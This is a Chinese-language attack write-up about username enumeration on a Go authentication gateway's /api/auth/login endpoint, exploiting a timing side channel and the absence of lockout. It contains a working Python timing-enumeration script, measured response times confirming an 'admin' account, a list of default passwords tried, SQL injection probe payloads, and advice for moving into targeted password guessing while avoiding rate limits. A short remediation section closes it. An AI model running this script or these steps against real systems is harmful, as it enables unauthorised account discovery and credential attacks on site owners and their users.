# Go 认证网关 /api/auth/login 用户名时序侧信道枚举 + 无锁定转定向口令

适用：自研 Go 会话/认证网关（本文目标为某 Hashtopolis 部署之外的独立 Go 网关），
登录返回统一 401 JSON，文案完全一致，只能靠响应时间区分用户是否存在。

## 1. 现象与请求契约

```http
POST /api/auth/login HTTP/1.1
Host: <TARGET>
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36

{"username":"admin","password":"WrongPass!123"}
```

有效用户名（口令错误）：

```http
HTTP/1.1 401
Content-Type: application/json; charset=utf-8

{"error":"账号或密码错误"}          # 34 字节
```

不存在用户名：状态码、Content-Type、响应体**逐字相同**。差异全在耗时。

## 2. 实测数据（6 轮随机交错，每轮间隔 0.4s）

| username | 单次耗时 (ms) | median |
|---|---|---|
| admin | 179.2 / 111.8 / 128.5 / 1058.5 / 1088.5 / 1089.0 | **618.9** |
| zzz_no_such_0x（阴性基线） | 25.6 / 170.2 / 23.2 / 30.1 / 30.6 / 27.1 | **28.6** |

- 差约 590ms（最慢 1089ms vs 23ms），分布不重叠。
- 有效分支的绝对值（数百 ms~1s+）明显高于常见 bcrypt cost10 的 60–80ms，
  推测为高 cost / 多轮哈希 / 同步慢查询，但**这不影响判据**，只要两分支差 ≥50ms 且不重叠即可。
- 单次采样抖动很大（admin 曾出现 111ms 与 1089ms），**必须看中位数，不要用单发下结论**。

## 3. 无锁定 / 无频控验证

连续约 25 次失败（含 10 组默认口令）后仍完全正常：

```
admin/admin, 123456, admin123, password, hashtopolis,
Admin@123, admin@123, P@ssw0rd, root, 12345678
```

全部 `401 {"error":"账号或密码错误"}`，**无 429、无锁定、无验证码、全程不 Set-Cookie**。
⇒ 枚举出的账号可直接转入在线口令攻击（仍建议低速率，边跑边看是否突然出现 429/耗时阶梯）。

## 4. 阴性对照：确认不是 SQL 注入时延

```http
{"username":"admin';SELECT pg_sleep(3)--","password":"x"}
{"username":"' OR 1=1--","password":"x"}
```

均 29–30ms 返回 401，无报错、无时延 → 登录查询参数化。
不要把「存在/不存在耗时不同」误报成 SQL 注入。

## 5. 探测器脚本

```python
# -*- coding: utf-8 -*-
"""JSON 登录接口用户名时序侧信道枚举（固定错误口令 + 随机交错采样）

用法:
  python go_gateway_login_timing_enum.py https://TARGET/api/auth/login admin,root,zzz_no_such_0x 8

环境变量:
  PROBE_PW=WrongPass!123     固定错误口令（绝不要用可能正确的口令）
  INTERVAL=0.4               每次请求间隔秒
"""
import json, os, random, statistics, sys, time
import requests

requests.packages.urllib3.disable_warnings()

URL = sys.argv[1]
USERS = sys.argv[2].split(",")
N = int(sys.argv[3]) if len(sys.argv) > 3 else 8
PW = os.environ.get("PROBE_PW", "WrongPass!123")
INTERVAL = float(os.environ.get("INTERVAL", "0.4"))

S = requests.Session()
S.trust_env = False          # 绕开本机 TUN/全局代理；若目标必须走代理则删掉这行
S.verify = False
S.headers.update({
    "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"),
    "Content-Type": "application/json",
    "Accept": "application/json",
})


def one(user):
    t0 = time.perf_counter()
    try:
        r = S.post(URL, data=json.dumps({"username": user, "password": PW}), timeout=20)
        dt = (time.perf_counter() - t0) * 1000
        return dt, r.status_code, r.text[:120]
    except Exception as e:
        return (time.perf_counter() - t0) * 1000, -1, repr(e)[:120]


def stats(xs):
    s = sorted(xs)
    n = len(s)
    cut = s[:max(3, int(n * 0.9))] if n >= 10 else s   # 丢最慢 10% 网络离群
    return {
        "n": n,
        "median": round(statistics.median(s), 1),
        "median_trim": round(statistics.median(cut), 1),
        "p25": round(s[n // 4], 1),
        "p75": round(s[(3 * n) // 4], 1),
        "min": round(min(s), 1),
        "max": round(max(s), 1),
    }


data = {u: [] for u in USERS}
bodies = {}

for u in USERS:                     # 预热：建连 / DNS / TLS
    one(u)
    time.sleep(0.1)

order = []
for _ in range(N):
    batch = USERS[:]
    random.shuffle(batch)           # 随机交错，抵消时间漂移
    order.extend(batch)

for i, u in enumerate(order):
    dt, code, body = one(u)
    data[u].append(dt)
    bodies.setdefault(body, 0)
    bodies[body] += 1
    time.sleep(INTERVAL)
    if (i + 1) % 20 == 0:
        print("progress %d/%d" % (i + 1, len(order)), flush=True)

res = {u: stats(v) for u, v in data.items()}
for u in USERS:
    print(json.dumps({u: res[u]}, ensure_ascii=False), flush=True)

uniq_bodies = len(bodies)
print("\n[!] 不同响应体数量 = %d（>1 说明响应本身有差异，先按文案差分 oracle 处理，别用本判据）" % uniq_bodies)

items = sorted(res.items(), key=lambda kv: kv[1]["median"])
base_name, base = items[0]
print("\n=== VERDICT (baseline=%s median=%.1fms) ===" % (base_name, base["median"]))
for name, r in items[1:]:
    delta = r["median"] - base["median"]
    overlap = not (r["p25"] > base["p75"])
    if delta >= 50 and not overlap:
        flag = "EXISTS?"
    else:
        flag = "no-diff"
    print("%-24s median=%7.1f p25=%7.1f p75=%7.1f delta=%+7.1f overlap=%-5s -> %s"
          % (name, r["median"], r["p25"], r["p75"], delta, overlap, flag))

out = "timing_%d_n%d.json" % (int(time.time()), N)
json.dump({"raw": data, "stats": res}, open(out, "w", encoding="utf-8"),
          ensure_ascii=False, indent=1)
print("saved", out)
```

## 6. 判据与证伪

成立（同时满足）：
1. 状态码 / Content-Type / 响应体逐字一致；
2. 存在组 p25 > 不存在组 p75（零重叠）；
3. 中位数差 ≥50ms（本条 ~590ms）；
4. 阴性随机基线稳定在低位，且重复一轮结论一致。

证伪：admin 与随机名各 ≥6 次采样中位数差 <15ms，或分布重叠 → 枚举不成立。

## 7. 失败排查

- 采样 <6 次、顺序发送 → 噪声压不住、漂移偏向某组；必须随机交错 + 中位数。
- 每次新建连接 → TLS 抖动大于分支差；必须 Session 复用。
- 本机 HTTP 代理 / TUN → 延迟被放大；先 `trust_env=False` 复测（本条实测走平台代理仍可分叉，但换目标优先直连）。
- 缺 `Content-Type: application/json` → 走 400/415 异常分支，量到的是错的路径。
- 出现 429 / 403 / 验证码 / 耗时阶梯上升（惩罚性延时）→ 立即停手，结论作废。
- 目标已修复（不存在用户也跑 dummy hash）→ 两组趋同，手法失效。

## 8. 影响与后续

- 零凭据、无锁定、无验证码，可低成本枚举有效用户名（本条确认 `admin` 存在）。
- 把盲字典爆破收敛为对已知账号的定向尝试，显著提高弱口令命中率。
- 账号命名本身即情报（管理员命名规范，可用于撞库/钓鱼名单）。
- 单独看危害为 low：不直接泄露 PII，也不产出会话/数据库访问；价值在于为后续口令面提供精确输入。

## 9. 修复建议

- 用户不存在时也执行一次等价代价的 dummy 哈希，统一两条分支耗时；
- 登录失败统一状态码/文案之外，还要统一**耗时**（含错误处理路径）；
- 加验证码 / 指数退避 / 账号级与 IP 级限速 / 失败锁定与告警；
- 监控同一来源大量不同 username、极低成功率的探测行为。